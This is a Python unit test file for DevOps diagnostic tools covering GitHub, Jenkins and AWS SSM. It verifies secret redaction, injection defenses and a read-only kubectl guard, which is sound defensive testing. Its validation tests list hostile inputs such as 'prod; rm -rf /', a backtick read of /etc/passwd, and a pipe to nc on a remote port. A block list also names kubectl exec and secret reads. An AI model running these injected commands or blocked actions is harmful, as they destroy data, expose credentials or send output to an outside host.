"""Unit tests for Step 2 Golden Standards and Step 3 Read-Only Diagnostic Tools.

Mocks external network calls (PyGithub, Jenkins HTTP API, and AWS SSM / EC2) to
verify deterministic behavior, tree filtering, injection defenses, and secret redaction boundaries.
"""

import base64
import unittest
from unittest.mock import MagicMock, patch

from tools.github_tool import analyze_repository, load_golden_standards
from tools.jenkins_tool import get_failed_build_log
from tools.aws_ssm_tool import get_k8s_cluster_diagnostics, validate_identifier, verify_read_only_commands


class TestGoldenStandards(unittest.TestCase):
    """Verify standards loader accurately extracts markdown guidelines."""

    def test_load_all_standards_for_repo_analysis(self) -> None:
        standards = load_golden_standards("analyze_repo")
        self.assertIn("Terraform Infrastructure as Code", standards)
        self.assertIn("Container Images & Dockerfiles", standards)
        self.assertIn("Kubernetes Workload Architecture", standards)
        self.assertIn("Declarative Jenkins Pipelines", standards)

    def test_load_targeted_standards(self) -> None:
        tf_standards = load_golden_standards("terraform")
        self.assertIn("e-commerce-artifactory", tf_standards)
        self.assertIn("use_lockfile = true", tf_standards)

        k8s_standards = load_golden_standards("k8s")
        self.assertIn("t3.small", k8s_standards)
        self.assertIn("ecr-registry-secret", k8s_standards)

        docker_standards = load_golden_standards("docker")
        self.assertIn("appuser", docker_standards)
        self.assertIn(".dockerignore", docker_standards)

        jenkins_standards = load_golden_standards("jenkins")
        self.assertIn("timestamps()", jenkins_standards)
        self.assertIn("export KUBECONFIG=/etc/kubernetes/admin.conf", jenkins_standards)


class TestGitHubTool(unittest.TestCase):
    """Verify GitHub repository analysis, noise filtering, and secret redaction."""

    @patch("tools.github_tool.Github")
    def test_analyze_repository_filtering_and_redaction(self, mock_github_cls) -> None:
        mock_gh = MagicMock()
        mock_github_cls.return_value = mock_gh
        mock_repo = MagicMock()
        mock_gh.get_repo.return_value = mock_repo

        mock_repo.default_branch = "main"
        mock_repo.description = "Production microservices platform"
        mock_repo.html_url = "https://github.com/org/sample-repo"

        # Mock recursive Git tree containing both valid artifacts and noisy folders
        paths = [
            ".git/HEAD",
            "node_modules/express/index.js",
            ".venv/lib/site-packages/dummy.py",
            "__pycache__/app.cpython-312.pyc",
            ".terraform/providers/aws.tf",
            "Dockerfile",
            "Jenkinsfile",
            "k8s/ingress.yaml",
            "environments/prod/main.tf",
            "package.json",
            "requirements.txt",
            ".env.example",
            "package-lock.json",
        ]

        mock_tree = MagicMock()
        mock_elements = []
        for p in paths:
            elem = MagicMock()
            elem.path = p
            mock_elements.append(elem)
        mock_tree.tree = mock_elements
        mock_repo.get_git_tree.return_value = mock_tree

        # Mock get_contents for .env.example with embedded credentials
        raw_env_content = (
            "DB_URL=postgresql://appuser:SuperP@ssw0rd2026!@postgres.internal:5432/appdb\n"
            "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n"
            "APP_ENV=prod\n"
        )
        mock_content_file = MagicMock()
        mock_content_file.content = base64.b64encode(raw_env_content.encode("utf-8")).decode("utf-8")
        mock_repo.get_contents.return_value = mock_content_file

        result = analyze_repository("org/sample-repo")

        # 1. Noise filtering checks
        sample_tree = result.get("tree_sample", [])
        self.assertNotIn("node_modules/express/index.js", sample_tree)
        self.assertNotIn(".terraform/providers/aws.tf", sample_tree)
        self.assertNotIn("package-lock.json", sample_tree)
        self.assertIn("Dockerfile", sample_tree)
        self.assertIn(".env.example", sample_tree)

        # 2. Technology detection checks
        detected_stack = result.get("detected_stack", {})
        self.assertTrue(detected_stack.get("has_dockerfile"))
        self.assertTrue(detected_stack.get("has_jenkinsfile"))
        self.assertTrue(detected_stack.get("has_k8s_manifests"))
        self.assertTrue(detected_stack.get("has_terraform"))
        self.assertIn("javascript/typescript", detected_stack.get("languages", []))
        self.assertIn("python", detected_stack.get("languages", []))

        # 3. Secret Redaction Boundary checks on key_files
        key_files = result.get("key_files", {})
        self.assertIn(".env.example", key_files)
        sanitized_env = key_files[".env.example"]
        self.assertNotIn("SuperP@ssw0rd2026!", sanitized_env)
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", sanitized_env)
        self.assertIn("[REDACTED_DB_PASSWORD]", sanitized_env)
        self.assertIn("[REDACTED_AWS_ACCESS_KEY]", sanitized_env)


class TestJenkinsTool(unittest.TestCase):
    """Verify Jenkins failure log retrieval, slicing, and credential scrubbing."""

    @patch("tools.jenkins_tool.get_settings")
    @patch("tools.jenkins_tool.requests.get")
    def test_get_failed_build_log_tail_and_redaction(self, mock_get, mock_get_settings) -> None:
        mock_settings = MagicMock()
        mock_settings.jenkins_url = "http://jenkins.internal:8080"
        mock_settings.jenkins_user = "admin"
        mock_settings.jenkins_api_token = None
        mock_get_settings.return_value = mock_settings

        # Mock metadata response
        mock_meta_resp = MagicMock()
        mock_meta_resp.status_code = 200
        mock_meta_resp.json.return_value = {
            "number": 105,
            "url": "http://jenkins.internal/job/e-commerce/105/",
            "result": "FAILURE",
        }

        # Mock console log with 200 lines and embedded credentials in tail
        lines = [f"[LINE {i}] executing step..." for i in range(1, 160)]
        lines.append("[LINE 160] Connecting postgresql://dbuser:MySecretDbP@ss@db.internal:5432/shop")
        lines.append("[LINE 170] AWS Auth AKIAIOSFODNN7EXAMPLE failed for session")
        lines.append("[LINE 180] Error: commit sha-1f446ce deployment failed on pod frontend-6f859d57b-x4k2l")
        full_console_text = "\n".join(lines)

        mock_console_resp = MagicMock()
        mock_console_resp.status_code = 200
        mock_console_resp.text = full_console_text

        # Configure mock_get to return metadata first, then consoleText
        mock_get.side_effect = [mock_meta_resp, mock_console_resp]

        result = get_failed_build_log("e-commerce", tail_lines=50)

        self.assertIsNone(result.get("error"))
        self.assertEqual(result.get("build_number"), 105)
        self.assertEqual(result.get("result"), "FAILURE")
        self.assertEqual(result.get("tail_lines"), 50)

        sanitized_log = result.get("console_log", "")
        # Secrets must be scrubbed
        self.assertNotIn("MySecretDbP@ss", sanitized_log)
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", sanitized_log)
        self.assertIn("[REDACTED_DB_PASSWORD]", sanitized_log)
        self.assertIn("[REDACTED_AWS_ACCESS_KEY]", sanitized_log)

        # Infrastructure identifiers must be preserved
        self.assertIn("sha-1f446ce", sanitized_log)
        self.assertIn("frontend-6f859d57b-x4k2l", sanitized_log)


class TestAWSSSMTool(unittest.TestCase):
    """Verify injection defense, read-only enforcement, and SSM execution."""

    def test_injection_defense_rejects_malicious_parameters(self) -> None:
        # Dangerous namespaces
        invalid_namespaces = [
            "prod; rm -rf /",
            "prod && whoami",
            "prod`cat /etc/passwd`",
            "prod | nc 1.2.3.4 4444",
            "prod$(reboot)",
            "PROD",  # Uppercase not allowed
            "prod/test",
        ]
        for ns in invalid_namespaces:
            with self.assertRaises(ValueError, msg=f"Namespace '{ns}' should fail validation"):
                get_k8s_cluster_diagnostics(namespace=ns)

        # Dangerous pod prefixes
        invalid_pods = [
            "task-service; rm -rf /",
            "task; cat /flag",
            "task-service & echo hacked",
            "task service",
        ]
        for pod in invalid_pods:
            with self.assertRaises(ValueError, msg=f"Pod prefix '{pod}' should fail validation"):
                get_k8s_cluster_diagnostics(namespace="prod", pod_prefix=pod)

    def test_read_only_command_guard_rejects_mutations(self) -> None:
        mutating_commands = [
            "kubectl apply -f manifest.yaml",
            "kubectl delete pod my-pod",
            "kubectl patch deployment my-deploy",
            "kubectl scale --replicas=0 deployment/app",
            "kubectl exec -it my-pod -- sh",
            "kubectl get secret my-secret -o yaml",
        ]
        for cmd in mutating_commands:
            with self.assertRaises(ValueError, msg=f"Command '{cmd}' should fail read-only guard"):
                verify_read_only_commands([cmd])

    @patch("tools.aws_ssm_tool.boto3.client")
    def test_k8s_cluster_diagnostics_execution_and_redaction(self, mock_boto_client) -> None:
        mock_ec2 = MagicMock()
        mock_ssm = MagicMock()

        def client_side_effect(service, **kwargs):
            if service == "ec2":
                return mock_ec2
            if service == "ssm":
                return mock_ssm
            return MagicMock()

        mock_boto_client.side_effect = client_side_effect

        # Mock EC2 describe_instances finding master node
        mock_ec2.describe_instances.return_value = {
            "Reservations": [
                {
                    "Instances": [
                        {"InstanceId": "i-0abcd1234ef56789a", "State": {"Name": "running"}}
                    ]
                }
            ]
        }

        # Mock SSM send_command
        mock_ssm.send_command.return_value = {
            "Command": {"CommandId": "cmd-test-uuid-9999"}
        }

        # Mock SSM get_command_invocation with output containing credentials
        raw_stdout = (
            "NAME                                  STATUS   ROLES           AGE   VERSION\n"
            "ip-10-0-1-50.ap-southeast-2.compute   Ready    control-plane   30d   v1.28.2\n"
            "Cluster ARN: arn:aws:eks:ap-southeast-2:123456789012:cluster/prod-k8s\n"
            "Pod: frontend-deployment-6f859d57b-x4k2l Running\n"
            "Env: AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n"
        )
        raw_stderr = "Warning: IAM Role arn:aws:iam::123456789012:role/K8sNodeRole session expired\n"

        mock_ssm.get_command_invocation.return_value = {
            "Status": "Success",
            "StandardOutputContent": raw_stdout,
            "StandardErrorContent": raw_stderr,
        }

        result = get_k8s_cluster_diagnostics(namespace="prod", pod_prefix="frontend-service")

        self.assertEqual(result.get("instance_id"), "i-0abcd1234ef56789a")
        self.assertEqual(result.get("status"), "Success")
        self.assertIsNone(result.get("error"))

        stdout = result.get("stdout", "")
        stderr = result.get("stderr", "")

        # Assert secrets and account IDs are redacted
        self.assertNotIn("123456789012", stdout)
        self.assertNotIn("123456789012", stderr)
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", stdout)
        self.assertIn("[REDACTED_AWS_ACCOUNT_ID]", stdout)
        self.assertIn("[REDACTED_AWS_ACCOUNT_ID]", stderr)
        self.assertIn("[REDACTED_AWS_ACCESS_KEY]", stdout)

        # Assert Kubernetes names are preserved
        self.assertIn("frontend-deployment-6f859d57b-x4k2l", stdout)
        self.assertIn("ip-10-0-1-50.ap-southeast-2.compute", stdout)


if __name__ == "__main__":
    unittest.main()
